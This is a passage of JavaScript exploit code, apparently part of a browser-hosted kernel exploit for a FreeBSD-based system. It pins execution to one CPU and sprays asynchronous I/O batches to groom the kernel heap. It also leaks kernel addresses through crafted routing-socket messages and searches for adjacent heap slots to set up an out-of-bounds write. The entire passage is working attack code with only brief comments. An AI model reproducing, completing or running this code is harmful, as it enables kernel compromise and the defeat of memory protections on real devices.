      return { ok: true, reused: 1, skipped: false, cpu: umaState.core,
               cpus: (umaState.allowed || []).slice(),
               probes: umaState.probes, markers: umaState.markers.slice(),
               d: umaState.d, pool: umaState.poolN, held: umaState.held,
               queue: umaState.queue.length,
               initialDrains: umaState.initialDrains,
               drainIndex: umaState.drainIndex,
               validationIndex: umaState.validationIndex,
               y: umaState.y, phase: umaState.phase,
               next: umaState.qpos, hit: umaState.hit ? 1 : 0,
               mapped: umaState.mappedN, risky: umaState.riskyN,
               known: umaState.knownAddrs.length };
    }
    if (umaState && umaState.failed) {
      return { ok: false, reused: 1,
               reason: umaState.reason || "uma calibration previously failed",
               cpu: umaState.core, d: umaState.d };
    }
    if (!aioStubReady())
      return { ok: false, reason: "aio stub unavailable" };
    if (!stubBytesOk(CPU_GET_RVA, CPU_GET_BYTES) ||
        !stubBytesOk(CPU_SET_RVA, CPU_SET_BYTES))
      return { ok: false, reason: "cpuset stub unavailable" };

    const st = {
      validated: false, failed: false, fatal: false, exhausted: false,
      hit: false, core: -1, d: 0, probes: 0, markers: [], poolN: aioRequestedN,
      queue: [], qpos: 0, held: 0, capacity: UMA_MAX_BATCHES,
      phase: "", y: null, initialDrains: 0, drainIndex: -1,
      validationIndex: -1, reason: "", mapped: false, mappedN: 0,
      riskyN: 0, addrByBatch: [], knownAddrs: [], clearIndex: -1,
      fCount: 0, henSlot: null, mapProbes: 0, safePid: 0, safeSeq: 0,
      safeMarker: 0, safeReq: null, safeRead: null, valid: [], allowed: [],
      routeFd: -1
    };
    let soB = -1, reqB = null, readB = null, haveOrig = false;
    let prev = null, seq = 0, pid = 0;
    const failUma = function (reason, retryable) {
      st.failed = !retryable;
      st.retryable = !!retryable;
      st.reason = String(reason);
      if (haveOrig) umaRestorePin(st);
      if (soB >= 0) {
        try { sc(SYS_close, [soB]); } catch (_) {}
        soB = -1;
      }
      if (!umaState || !umaState.validated) umaState = st;
      return { ok: false, reason: st.reason, cpu: st.core, d: st.d,
               cpus: (st.allowed || []).slice(),
               probes: st.probes, markers: st.markers.slice(),
               pool: st.poolN, held: st.held, queue: st.queue.length,
               reused: 0, failed: retryable ? 0 : 1,
               retryable: retryable ? 1 : 0 };
    };
    try {
      st.req = alloc(AIO_BYTES);
      st.ids = alloc(AIO_COUNT * 4);
      st.states = alloc(AIO_COUNT * 4);
      st.errs = alloc(AIO_COUNT * 4);
      st.idsAll = alloc(st.capacity * AIO_COUNT * 4);
      st.origMask = alloc(16);
      st.oneMask = alloc(16);
      st.verifyMask = alloc(16);
      reqB = alloc(0x200);
      readB = alloc(0x800);
      st.safeReq = reqB;
      st.safeRead = readB;
    } catch (e) {
      return failUma("alloc:" + String(e));
    }
    st.req.u8.fill(0);
    for (let i = 0; i < AIO_COUNT; i++)
      st.req.dv.setInt32(i * 0x28 + 0x20, -1, true);

    let sr;
    try { sr = sc(SYS_socket, [17, 3, 0]); }
    catch (e) { return failUma("socket-call:" + String(e)); }
    soB = sr.i32;
    if (soB < 0)
      return failUma("socket failed:" + String(soB));

    const aff = function (maskBuf) {
      try {
        return aioRet32(env.callAddr(base.add32(CPU_GET_RVA),
          [3, 1, Q(0xffffffff, 0xffffffff), 16, maskBuf.at]));
      } catch (_) { return -1; }
    };
    st.origMask.u8.fill(0);
    st.oneMask.u8.fill(0);
    st.verifyMask.u8.fill(0);
    if (aff(st.origMask) !== 0)
      return failUma("getaffinity-failed");
    haveOrig = true;
    const allowed = [];
    for (let bit = 0; bit < 128; bit++) {
      if (st.origMask.u8[bit >> 3] & (1 << (bit & 7))) allowed.push(bit);
    }
    if (!allowed.length)
      return failUma("no-allowed-cpu");
    st.allowed = allowed;
    const core = allowed[(Math.max(1, attemptNo || 1) - 1) % allowed.length];
    st.core = core;
    st.oneMask.u8[core >> 3] |= (1 << (core & 7));
    if (umaSetAff(st, st.oneMask) !== 0)
      return failUma("setaffinity-failed cpu=" + core);
    if (aff(st.verifyMask) !== 0)
      return failUma("verify-affinity-failed cpu=" + core);
    let onlyCore = true;
    for (let bit = 0; bit < 128; bit++) {
      const isSet = !!(st.verifyMask.u8[bit >> 3] & (1 << (bit & 7)));
      if (isSet !== (bit === core)) { onlyCore = false; break; }
    }
    if (!onlyCore)
      return failUma("pin-verify-failed cpu=" + core);

    try {
      const pr = sc(SYS_getpid, []);
      pid = pr.i32;
    } catch (_) { pid = 0; }
    st.safePid = pid;
    seq = (0x7200 + (Date.now() & 0x3ff)) >>> 0;
    st.safeSeq = seq;
    const nap = function (ms) {
      return new Promise(function (resolve) { setTimeout(resolve, ms); });
    };
    const qadd = function (a, n) {
      const lo = (a.low + n) >>> 0;
      const carry = lo < (a.low >>> 0) ? 1 : 0;
      return Q(lo, (a.hi + carry) >>> 0);
    };
    const qsub = function (a, n) {
      const lo = (a.low - n) >>> 0;
      const borrow = (a.low >>> 0) < (n >>> 0) ? 1 : 0;
      return Q(lo, (a.hi - borrow) >>> 0);
    };
    const prepReq = function (marker, s) {
      reqB.u8.fill(0);
      reqB.dv.setUint16(0, 0x200, true);
      reqB.u8[2] = 5; reqB.u8[3] = 4;
      reqB.dv.setInt32(0x0c, 0x03, true);
      reqB.dv.setInt32(0x10, pid, true);
      reqB.dv.setInt32(0x14, s, true);
      reqB.u8[0x98] = 0x10; reqB.u8[0x99] = 2;
      reqB.u8[0x9c] = 127; reqB.u8[0x9f] = 1;
      reqB.u8[0xa8] = 0x40; reqB.u8[0xa9] = 1;
      for (let j = 2; j < 0x40; j++) reqB.u8[0xa8 + j] = 0x41;
      reqB.dv.setUint32(0xaa, marker >>> 0, true);
    };
    const sendReq = function (marker) {
      prepReq(marker, ++seq);
      return sc(SYS_write, [soB, reqB.at, 0x200]);
    };
    const readMiss = async function (marker) {
      for (let tries = 0; tries < 120; tries++) {
        readB.u8.fill(0);
        let r;
        try {
          r = sc(SYS_recvfrom, [soB, readB.at, 0x800, 0x80, 0, 0]);
        } catch (e) {
          return { ok: false, reason: "recvfrom-call:" + String(e) };
        }
        if (r.i32 > 0) {
          if (readB.u8[3] === 7 && r.i32 >= 0xd8 &&
              readB.u8[0x98] === 0x40 && readB.u8[0x99] === 1 &&
              readB.dv.getUint32(0x9a, true) === (marker >>> 0)) {
            const dst = getQ(readB, 0x98 + 0x1c);
            const gw = getQ(readB, 0x98 + 0x24);
            if (!sameAddr(qadd(dst, 0x10), gw))
              return { ok: false, reason: "miss-dst-gw-mismatch" };
            const a = qsub(dst, 0x98), b = qsub(gw, 0xa8);
            if (!sameAddr(a, b))
              return { ok: false, reason: "miss-base-mismatch" };
            if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
              return { ok: false, reason: "miss-base-check" };
            return { ok: true, base: a };
          }
        }
        await nap(10);
      }
      return { ok: false, reason: "miss-timeout" };
    };
    /* Synchronous Y ownership check: no event-loop yield while Y is free. */
    const readMissSync = function (marker) {
      for (let tries = 0; tries < 2048; tries++) {
        readB.u8.fill(0);
        let r;
        try {
          r = sc(SYS_recvfrom, [soB, readB.at, 0x800, 0x80, 0, 0]);
        } catch (e) {
          return { ok: false, reason: "sync-recv-call:" + String(e) };
        }
        if (r.i32 > 0) {
          if (readB.u8[3] === 7 && r.i32 >= 0xd8 &&
              readB.u8[0x98] === 0x40 && readB.u8[0x99] === 1 &&
              readB.dv.getUint32(0x9a, true) === (marker >>> 0)) {
            const dst = getQ(readB, 0x98 + 0x1c);
            const gw = getQ(readB, 0x98 + 0x24);
            if (!sameAddr(qadd(dst, 0x10), gw))
              return { ok: false, reason: "sync-miss-dst-gw-mismatch" };
            const a = qsub(dst, 0x98), b = qsub(gw, 0xa8);
            if (!sameAddr(a, b))
              return { ok: false, reason: "sync-miss-base-mismatch" };
            if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
              return { ok: false, reason: "sync-miss-base-check" };
            return { ok: true, base: a };
          }
          continue;
        }
      }
      return { ok: false, reason: "sync-miss-timeout" };
    };
    /* Allocate the main candidate pool first, on the pinned CPU. */
    for (let k = 0; k < st.poolN; k++) {
      const ba = umaAllocBatch(st, true);
      if (!ba.ok)
        return failUma("pool batch " + k + ": " + ba.reason, true);
    }

    for (let i = 1; i <= UMA_MAX_PROBES; i++) {
      const marker = (0x52452100 + i) >>> 0;
      let wr;
      try { wr = sendReq(marker); }
      catch (e) { return failUma("probe" + i + " write-call:" + String(e), true); }
      if (wr.i32 !== 0x200)
        return failUma("probe" + i + " write=" + String(wr.i32), true);
      const pr = await readMiss(marker);
      if (!pr.ok)
        return failUma("probe" + i + " " + pr.reason, true);
      st.probes = i;
      if (prev && sameAddr(prev, pr.base))
        st.markers.push(i);
      prev = pr.base;
      if (st.markers.length >= 2) break;
    }
    if (st.markers.length < 2)
      return failUma("no two swap markers probes=" + st.probes, true);
    const d = st.markers[1] - st.markers[0];
    if (d < 1)
      return failUma("bad cycle d=" + d, true);
    st.d = d;
    const Y = prev;
    if (d > 2) {
      const drains = d - 2;
      for (let k = 0; k < drains; k++) {
        const ba = umaAllocBatch(st, true);
        if (!ba.ok)
          return failUma("initial drain " + k + ": " + ba.reason, true);
      }
      st.initialDrains = drains;
    }
    if (d >= 2) {
      const v = umaAllocBatch(st, true);
      if (!v.ok)
        return failUma("validation drain: " + v.reason, true);
      st.drainIndex = v.index;
    }
    const w = umaAllocBatch(st, false);
    if (!w.ok)
      return failUma("validation batch: " + w.reason, true);
    st.validationIndex = w.index;
    const wp = await umaPollBatch(st, w.index);
    if (!wp.ok)
      return failUma("validation poll: " + wp.reason, true);
    const wd = umaDeleteBatch(st, w.index);
    if (!wd.ok)
      return failUma("validation delete: " + wd.reason, true);
    const markerV = 0x52452fff;
    let wrV;
    try { wrV = sendReq(markerV); }
    catch (e) { return failUma("validation write-call:" + String(e), true); }
    if (wrV.i32 !== 0x200)
      return failUma("validation write=" + String(wrV.i32), true);
    const pv = await readMiss(markerV);
    if (!pv.ok)
      return failUma("validation " + pv.reason, true);
    if (!sameAddr(pv.base, Y))
      return failUma("validation mismatch got=" + hex(pv.base) +
        " want=" + hex(Y), true);

    st.y = Y;

    /* Safe-only candidate address mapping.  Consume the known Y item into a
       held AIO batch to leave A=0/F=0, then for each candidate: delete it
       (F=1), leak its address with a safe DST|GATEWAY route request (which
       takes and frees that slot), and submit a replacement AIO batch that
       takes the same known address.  No OOB is involved. */
    const clearB = umaAllocBatch(st, false);
    if (!clearB.ok)
      return failUma("map clear batch: " + clearB.reason, true);
    st.clearIndex = clearB.index;
    const knownAddrs = [Y];
    const knownIdx = [clearB.index];
    const addrByBatch = [];
    addrByBatch[clearB.index] = Y;
    if (umaDrainExtra > 0) {
      for (let cdi = 0; cdi < umaDrainExtra; cdi++) {
        const cdr = umaAllocBatch(st, false);
        if (!cdr.ok) break;
      }
    }
    const origQueue = st.queue.slice();
    let mappedIndices = [];
    let earlyPair = null;
    for (let mi = 0; mi < origQueue.length; mi++) {
      const idx = origQueue[mi];
      const mp = await umaPollBatch(st, idx);
      if (!mp.ok)
        return failUma("map poll " + mi + ": " + mp.reason, true);
      const md = umaDeleteBatch(st, idx);
      if (!md.ok)
        return failUma("map delete " + mi + ": " + md.reason, true);
      const marker = (0x52460000 + mi + 1) >>> 0;
      let mw;
      try { mw = sendReq(marker); }
      catch (e) { return failUma("map write-call " + mi + ": " + String(e), true); }
      if (mw.i32 !== 0x200)
        return failUma("map write " + mi + "=" + String(mw.i32), true);
      const mr = await readMiss(marker);
      if (!mr.ok)
        return failUma("map probe " + mi + " " + mr.reason, true);
      const A = mr.base;
      let dupK = -1;
      for (let k = 0; k < knownAddrs.length; k++) {
        if (sameAddr(knownAddrs[k], A)) { dupK = k; break; }
      }
      if (dupK >= 0)
        return failUma("map duplicate addr " + hex(A) + " at " + mi +
          " prev=" + (dupK === 0 ? "clear" : origQueue[dupK - 1]), true);
      const rep = umaReplaceBatch(st, idx);
      if (!rep.ok)
        return failUma("map replace " + mi + ": " + rep.reason, true);
      /* Early-stop mapping: as soon as two mapped candidates are 0x200
         apart we have a valid X/Y pair.  Mapping the rest only adds async
         rounds, JS allocations/GC pressure, and late duplicate failures. */
      let pairNow = null;
      if (umaKqFindAdjacent && earlyStopEnabled) {
        for (let k = 0; k < knownAddrs.length; k++) {
          if (sameAddr(qadd(knownAddrs[k], 0x200), A)) {
            pairNow = { x: knownIdx[k], y: idx,
                        xAddr: knownAddrs[k], yAddr: A };
            break;
          }
          if (sameAddr(qadd(A, 0x200), knownAddrs[k])) {
            pairNow = { x: idx, y: knownIdx[k],
                        xAddr: A, yAddr: knownAddrs[k] };
            break;
          }
        }
      }
      addrByBatch[idx] = A;
      knownAddrs.push(A);
      knownIdx.push(idx);
      st.mapProbes++;
      mappedIndices.push(idx);
      if (pairNow) { earlyPair = pairNow; break; }
    }
    const allCand = earlyPair
      ? mappedIndices.concat([clearB.index])
      : origQueue.concat([clearB.index]);
    const risky = [];
    for (let ci = 0; ci < allCand.length; ci++) {
      const idx = allCand[ci];
      const A = addrByBatch[idx];
      if (!A)
        return failUma("map missing addr batch " + idx, true);
      const succ = qadd(A, 0x200);
      let isKnown = false;
      for (let k = 0; k < knownAddrs.length; k++) {
        if (sameAddr(knownAddrs[k], succ)) { isKnown = true; break; }
      }
      if (!isKnown) risky.push(idx);
    }
    st.addrByBatch = addrByBatch;
    st.knownAddrs = knownAddrs;
    st.queue = risky;
    st.mappedN = allCand.length;
    st.riskyN = risky.length;
    st.mapped = true;
    st.fCount = 0;
    st.phase = "MAPPED";
    st.validated = true;
    st.safeSeq = seq;
    if (umaKqFindAdjacent) {
      const held = [];
      for (let hi = 0; hi < allCand.length; hi++) {
        const idx = allCand[hi];
        if (!st.valid[idx] || !addrByBatch[idx]) continue;
        held.push({ i: idx, a: addrByBatch[idx] });
      }
      const pairs = [];
      if (earlyPair) {
        pairs.push(earlyPair);
      } else {
        for (let ai = 0; ai < held.length; ai++) {
          const want = qadd(held[ai].a, 0x200);
          for (let bi = 0; bi < held.length; bi++) {
            if (ai === bi) continue;
            if (sameAddr(held[bi].a, want))
              pairs.push({ x: held[ai].i, y: held[bi].i,
                xAddr: held[ai].a, yAddr: held[bi].a });
          }
        }
      }
      if (!pairs.length)
        return failUma("no adjacent held AIO pair", false);
      let pair = null;
      if (earlyPair) {
        pair = earlyPair;
      } else {
        for (let pi = 0; pi < pairs.length; pi++) {
          if (pairs[pi].y === clearB.index) { pair = pairs[pi]; break; }
        }
        if (!pair) pair = pairs[0];
      }

      let xp = await umaPollBatch(st, pair.x);
      if (!xp.ok)
        return failUma("kq X check poll: " + xp.reason, true);
      let xd = umaDeleteBatch(st, pair.x);
      if (!xd.ok)
        return failUma("kq X check delete: " + xd.reason, true);
      const mX = 0x5247f101;
      let xw;
      try { xw = sendReq(mX); }
      catch (e) {
        return failUma("kq X check write-call: " + String(e), true);
      }
      if (xw.i32 !== 0x200)
        return failUma("kq X check write=" + String(xw.i32), true);
      const xr = await readMiss(mX);
      if (!xr.ok)
        return failUma("kq X check " + xr.reason, true);
      if (!sameAddr(xr.base, pair.xAddr))
        return failUma("kq X check got=" + hex(xr.base) +
          " want=" + hex(pair.xAddr), true);

      let yp = await umaPollBatch(st, pair.y);
      if (!yp.ok)
        return failUma("kq Y check poll: " + yp.reason, true);
      let yd = umaDeleteBatch(st, pair.y);
      if (!yd.ok)
        return failUma("kq Y check delete: " + yd.reason, true);
      const mY = 0x5247f102;
      let yw;
      try { yw = sendReq(mY); }
      catch (e) {
        return failUma("kq Y check write-call: " + String(e), true);
      }
      if (yw.i32 !== 0x200)
        return failUma("kq Y check write=" + String(yw.i32), true);
      const yr = readMissSync(mY);
      if (!yr.ok)
        return failUma("kq Y check " + yr.reason, true);
      if (!sameAddr(yr.base, pair.yAddr))
        return failUma("kq Y check got=" + hex(yr.base) +
          " want=" + hex(pair.yAddr), true);

      let d2;
      try { d2 = umaAllocBatch(st, false); }
      catch (e) {
        return failUma("kq restore X alloc-call: " + String(e), true);
      }
      if (!d2.ok)
        return failUma("kq restore X alloc: " + d2.reason, true);
      let ny;
      try { ny = umaAllocBatch(st, false); }
      catch (e) {
        return failUma("kq restore Y alloc-call: " + String(e), true);
      }
      if (!ny.ok)
        return failUma("kq restore Y alloc: " + ny.reason, true);
      let d2p = await umaPollBatch(st, d2.index);
      if (!d2p.ok)
        return failUma("kq restore X poll: " + d2p.reason, true);
      let d2d = umaDeleteBatch(st, d2.index);
      if (!d2d.ok)
        return failUma("kq restore X delete: " + d2d.reason, true);
      st.addrByBatch[ny.index] = pair.yAddr;

      let d3;
      try { d3 = umaAllocBatch(st, false); }
      catch (e) {
        return failUma("kq restore X check-call: " + String(e), true);
      }
      if (!d3.ok)
        return failUma("kq restore X check alloc: " + d3.reason, true);
      let d3p = await umaPollBatch(st, d3.index);
      if (!d3p.ok)
        return failUma("kq restore X check poll: " + d3p.reason, true);
      let d3d = umaDeleteBatch(st, d3.index);
      if (!d3d.ok)
        return failUma("kq restore X check delete: " + d3d.reason, true);
      const mX2 = 0x5247f103;
      let xw2;
      try { xw2 = sendReq(mX2); }
      catch (e) {
        return failUma("kq X check write-call: " + String(e), true);
      }
      if (xw2.i32 !== 0x200)
        return failUma("kq X check write=" + String(xw2.i32), true);
      const xr2 = await readMiss(mX2);
      if (!xr2.ok)
        return failUma("kq X check " + xr2.reason, true);
      if (!sameAddr(xr2.base, pair.xAddr))
        return failUma("kq X check got=" + hex(xr2.base) +
          " want=" + hex(pair.xAddr), true);

      st.kqReady = { xIdx: pair.x, xAddr: pair.xAddr,
        yIdx: ny.index, yAddr: pair.yAddr, scanned: allCand.length };
      st.phase = "KQ_READY";
      st.safeSeq = seq;
    }
    if (soB >= 0) {
      if (umaKeepRoute) st.routeFd = soB;
      else { try { sc(SYS_close, [soB]); } catch (_) {} }
      soB = -1;
    }
    umaState = st;
    return { ok: true, reused: 0, skipped: false, cpu: st.core,
             cpus: st.allowed.slice(),
             probes: st.probes, markers: st.markers.slice(), d: st.d,
             pool: st.poolN, held: st.held, queue: st.queue.length,
             initialDrains: st.initialDrains, drainIndex: st.drainIndex,
             validationIndex: st.validationIndex, y: st.y,
             phase: st.phase, mapped: st.mappedN, risky: st.riskyN,
             known: st.knownAddrs.length };
  };
  const umaCleanupAttempt = async function (st) {
    if (!st || !st.valid) return { ok: true, deleted: 0, failed: 0 };
    let deleted = 0, failed = 0;
    for (let idx = 0; idx < st.held; idx++) {
      if (!st.valid[idx]) continue;
      await umaPollBatch(st, idx);
      const d = umaDeleteBatch(st, idx);
      if (d.ok) deleted++;
      else failed++;
    }
    return { ok: failed === 0, deleted: deleted, failed: failed };
  };
  /* Drop every reference held by a failed calibration attempt so JSC can
     reclaim its userland buffers before another mapping attempt.  Kernel AIO
     entries must already have been deleted by umaCleanupAttempt. */
  const umaReleaseAttempt = function (st) {
    if (!st) return;
    try {
      st.req = null; st.ids = null; st.states = null; st.errs = null;
      st.idsAll = null; st.origMask = null; st.oneMask = null;
      st.verifyMask = null; st.safeReq = null; st.safeRead = null;
      st.addrByBatch = []; st.knownAddrs = []; st.queue = [];
      st.valid = []; st.allowed = [];
    } catch (_) {}
  };
  const umaCalibrationSelfTest = async function () {
    const retryReasons = [];
    for (let attempt = 1; attempt <= UMA_MAP_ATTEMPTS; attempt++) {
      await new Promise(function (resolve) {
        setTimeout(resolve, attempt === 1 ? 500 : 200);
      });
      if (kqTraceLevel >= 3 && attempt > 1) {
        try { rawReport("OOB UMA ATTEMPT " + attempt + " start pool=" +
          (umaState && umaState.poolN ? umaState.poolN : aioRequestedN)); }
        catch (_) {}
      }
      const res = await umaCalibrationAttempt(attempt);
      if (res) {
        res.mapRetries = attempt - 1;
        if (retryReasons.length)
          res.mapRetryReasons = retryReasons.slice();
      }
      if (!res || res.ok) return res;
      if (kqTraceLevel >= 3) {
        try { rawReport("OOB UMA ATTEMPT " + attempt + " fail retryable=" +
          (res.retryable ? 1 : 0) + " reason=" + String(res.reason) +
          " probes=" + (res.probes || 0) + " d=" + (res.d || 0) +
          " held=" + (res.held || 0) + " queue=" + (res.queue || 0)); }
        catch (_) {}
      }
      if (!res.retryable) return res;
      retryReasons.push(res.reason);
      const failedSt = umaState;
      if (attempt >= UMA_MAP_ATTEMPTS) {
        if (failedSt) {
          failedSt.failed = true;
          failedSt.retryable = false;
          failedSt.reason = res.reason;
          umaState = failedSt;
        }
        res.failed = 1;
        res.retryable = 0;
        return res;
      }
      await umaCleanupAttempt(failedSt);
      umaState = null;
      umaReleaseAttempt(failedSt);
    }
    return { ok: false, reason: "uma mapping attempts exhausted" };
  };
  const aioReuseSelfTest = async function () {
    if (!aioRequested || !aioActive || !aioReuseRequested)
      return { ok: true, skipped: true };
    if (!aioStubReady())
      return { ok: false, reason: "aio stub unavailable" };
    let reqB, readB, aioReq, aioIds, aioStates, aioErrs, aioIdsAll;
    let origMask, oneMask, verifyMask;
    let haveOrig = false, pinnedCore = -1;
    try {
      reqB = alloc(0x200);
      readB = alloc(0x800);
      aioReq = alloc(AIO_BYTES);
      aioIds = alloc(AIO_COUNT * 4);
      aioStates = alloc(AIO_COUNT * 4);
      aioErrs = alloc(AIO_COUNT * 4);
      aioIdsAll = alloc(16 * AIO_COUNT * 4);
      origMask = alloc(16);
      oneMask = alloc(16);
      verifyMask = alloc(16);
    } catch (e) {
      return { ok: false, reason: "reuse alloc:" + String(e) };
    }
    aioReq.u8.fill(0);
    for (let i = 0; i < AIO_COUNT; i++)
      aioReq.dv.setInt32(i * 0x28 + 0x20, -1, true);
    const sr = sc(SYS_socket, [17, 3, 0]);
    const soB = sr.i32;
    if (soB < 0)
      return { ok: false, reason: "reuse socket failed:" + String(soB) };
    try {
      let pid = 0;
      try { const pr = sc(SYS_getpid, []); pid = pr.i32; } catch (_) {}
      let seq = (0x7100 + (Date.now() & 0x3ff)) >>> 0;
      if (!stubBytesOk(CPU_GET_RVA, CPU_GET_BYTES) ||
          !stubBytesOk(CPU_SET_RVA, CPU_SET_BYTES))
        return { ok: false, reason: "cpuset-stub-unavailable" };
      const aff = function (maskBuf) {
        try {
          return aioRet32(env.callAddr(base.add32(CPU_GET_RVA),
            [3, 1, Q(0xffffffff, 0xffffffff), 16, maskBuf.at]));
        } catch (_) { return -1; }
      };
      const setaff = function (maskBuf) {
        try {
          return aioRet32(env.callAddr(base.add32(CPU_SET_RVA),
            [3, 1, Q(0xffffffff, 0xffffffff), 16, maskBuf.at]));
        } catch (_) { return -1; }
      };
      origMask.u8.fill(0);
      if (aff(origMask) !== 0)
        return { ok: false, reason: "getaffinity-failed" };
      haveOrig = true;
      let core = -1;
      for (let bit = 0; bit < 128; bit++) {
        if (origMask.u8[bit >> 3] & (1 << (bit & 7))) { core = bit; break; }
      }
      if (core < 0) return { ok: false, reason: "no-allowed-cpu" };
      oneMask.u8.fill(0);
      oneMask.u8[core >> 3] |= (1 << (core & 7));
      if (setaff(oneMask) !== 0)
        return { ok: false, reason: "setaffinity-failed", cpu: core };
      verifyMask.u8.fill(0);
      if (aff(verifyMask) !== 0)
        return { ok: false, reason: "verify-affinity-failed", cpu: core };
      let onlyCore = true;
      for (let bit = 0; bit < 128; bit++) {
        const isSet = !!(verifyMask.u8[bit >> 3] & (1 << (bit & 7)));
        if (isSet !== (bit === core)) { onlyCore = false; break; }
      }
      if (!onlyCore)
        return { ok: false, reason: "pin-verify-failed", cpu: core };
      pinnedCore = core;
      const nap = function (ms) {
        return new Promise(function (resolve) { setTimeout(resolve, ms); });
      };
      const qadd = function (a, n) {
        const lo = (a.low + n) >>> 0;
        const carry = lo < (a.low >>> 0) ? 1 : 0;
        return Q(lo, (a.hi + carry) >>> 0);
      };
      const qsub = function (a, n) {
        const lo = (a.low - n) >>> 0;
        const borrow = (a.low >>> 0) < (n >>> 0) ? 1 : 0;
        return Q(lo, (a.hi - borrow) >>> 0);
      };
      const prepReq = function (marker, s) {
        reqB.u8.fill(0);
        reqB.dv.setUint16(0, 0x200, true);
        reqB.u8[2] = 5; reqB.u8[3] = 4;
        reqB.dv.setInt32(0x0c, 0x03, true);
        reqB.dv.setInt32(0x10, pid, true);
        reqB.dv.setInt32(0x14, s, true);
        reqB.u8[0x98] = 0x10; reqB.u8[0x99] = 2;
        reqB.u8[0x9c] = 127; reqB.u8[0x9f] = 1;
        reqB.u8[0xa8] = 0x40; reqB.u8[0xa9] = 1;
        for (let j = 2; j < 0x40; j++) reqB.u8[0xa8 + j] = 0x41;
        reqB.dv.setUint32(0xaa, marker >>> 0, true);
      };
      const sendReq = function (marker) {
        prepReq(marker, ++seq);
        return sc(SYS_write, [soB, reqB.at, 0x200]);
      };
      const readMiss = async function (marker) {
        for (let tries = 0; tries < 120; tries++) {
          readB.u8.fill(0);
          let r;
          try {
            r = sc(SYS_recvfrom, [soB, readB.at, 0x800, 0x80, 0, 0]);
          } catch (e) {
            return { ok: false, reason: "recvfrom-call:" + String(e) };
          }
          if (r.i32 > 0) {
            if (readB.u8[3] === 7 && r.i32 >= 0xd8 &&
                readB.u8[0x98] === 0x40 && readB.u8[0x99] === 1 &&
                readB.dv.getUint32(0x9a, true) === (marker >>> 0)) {
              const dst = getQ(readB, 0x98 + 0x1c);
              const gw = getQ(readB, 0x98 + 0x24);
              if (!sameAddr(qadd(dst, 0x10), gw))
                return { ok: false, reason: "miss-dst-gw-mismatch" };
              const a = qsub(dst, 0x98), b = qsub(gw, 0xa8);
              if (!sameAddr(a, b))
                return { ok: false, reason: "miss-base-mismatch" };
              if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
                return { ok: false, reason: "miss-base-check" };
              return { ok: true, base: a };
            }
          }
          await nap(10);
        }
        return { ok: false, reason: "miss-timeout" };
      };
      const submitBatch = function () {
        let sub;
        try {
          sub = env.callAddr(base.add32(AIO_SUBMIT_RVA),
            [0x1002, aioReq.at, AIO_COUNT, 3, aioIds.at]);
        } catch (e) {
          return { ok: false, reason: "submit-call:" + String(e) };
        }
        const v = aioRet32(sub);
        if (v !== 0) return { ok: false, reason: "submit-ret=" + v };
        return { ok: true };
      };
      const copyBatchIds = function (k) {
        const off = k * AIO_COUNT * 4;
        for (let i = 0; i < AIO_COUNT; i++)
          aioIds.dv.setUint32(i * 4,
            aioIdsAll.dv.getUint32(off + i * 4, true), true);
      };
      const deleteBatch = async function (k) {
        copyBatchIds(k);
        const poll = await aioPollIds(aioIds, aioStates);
        if (!poll.ok)
          return { ok: false, reason: poll.reason, states: poll.states };
        const del = aioDeleteIds(aioIds, aioErrs);
        if (!del.ok)
          return { ok: false, reason: del.reason, states: poll.states,
                   errs: del.errs };
        return { ok: true, states: poll.states, errs: del.errs };
      };
      const markerR0 = 0x52450020, markerHold = 0x52450021;
      const wr0 = sendReq(markerR0);
      if (wr0.i32 !== 0x200)
        return { ok: false, reason: "r0-write:" + String(wr0.i32) };
      const N = 16;
      let held = 0;
      for (let k = 0; k < N; k++) {
        const sb = submitBatch();
        if (!sb.ok) {
          if (!held)
            return { ok: false, reason: "batch0-" + sb.reason,
                     cpu: pinnedCore };
          break;
        }
        const off = k * AIO_COUNT * 4;
        for (let i = 0; i < AIO_COUNT; i++)
          aioIdsAll.dv.setUint32(off + i * 4,
            aioIds.dv.getUint32(i * 4, true), true);
        held++;
      }
      if (!held)
        return { ok: false, reason: "no-aio-batches", cpu: pinnedCore };
      const p0 = await readMiss(markerR0);
      if (!p0.ok) {
        for (let k = 0; k < held; k++) {
          try { await deleteBatch(k); } catch (_) {}
        }
        return { ok: false, reason: "r0-" + p0.reason, held: held,
                 cpu: pinnedCore };
      }
      const r0 = p0.base;
      const wrHold = sendReq(markerHold);
      if (wrHold.i32 !== 0x200) {
        for (let k = 0; k < held; k++) {
          try { await deleteBatch(k); } catch (_) {}
        }
        return { ok: false, reason: "hold-write:" + String(wrHold.i32),
                 held: held, r0: r0, cpu: pinnedCore };
      }
      const pHold = await readMiss(markerHold);
      if (!pHold.ok) {
        for (let k = 0; k < held; k++) {
          try { await deleteBatch(k); } catch (_) {}
        }
        return { ok: false, reason: "hold-" + pHold.reason, held: held,
                 r0: r0, cpu: pinnedCore };
      }
      const rHold = pHold.base;
      if (sameAddr(r0, rHold)) {
        for (let k = 0; k < held; k++) {
          try { await deleteBatch(k); } catch (_) {}
        }
        return { ok: false, reason: "r0-not-held", held: held,
                 r0: r0, rHold: rHold, cpu: pinnedCore };
      }
      let found = 0, scan = [], lastStates = null, lastErrs = null;
      for (let k = 0; k < held; k++) {
        const bd = await deleteBatch(k);
        if (!bd.ok) {
          for (let j = k + 1; j < held; j++) {
            try { await deleteBatch(j); } catch (_) {}
          }
          return { ok: false, reason: "batch" + (k + 1) + "-" + bd.reason,
                   held: held, r0: r0, rHold: rHold, scan: scan,
                   cpu: pinnedCore, states: bd.states, errs: bd.errs };
        }
        const marker = 0x52450100 + k;
        const wr = sendReq(marker);
        if (wr.i32 !== 0x200) {
          for (let j = k + 1; j < held; j++) {
            try { await deleteBatch(j); } catch (_) {}
          }
          return { ok: false, reason: "scan-write" + (k + 1) + ":" +
                   String(wr.i32), held: held, r0: r0, rHold: rHold,
                   scan: scan, cpu: pinnedCore };
        }
        const pk = await readMiss(marker);
        if (!pk.ok) {
          for (let j = k + 1; j < held; j++) {
            try { await deleteBatch(j); } catch (_) {}
          }
          return { ok: false, reason: "scan" + (k + 1) + "-" + pk.reason,
                   held: held, r0: r0, rHold: rHold, scan: scan,
                   cpu: pinnedCore };
        }
        scan.push({ k: k + 1, r: pk.base });
        lastStates = bd.states; lastErrs = bd.errs;
        if (sameAddr(pk.base, r0)) { found = k + 1; break; }
      }
      if (!found) {
        return { ok: false, reason: "no-batch-restored-r0", held: held,
                 r0: r0, rHold: rHold, scanned: scan.length, scan: scan,
                 cpu: pinnedCore, states: lastStates, errs: lastErrs };
      }
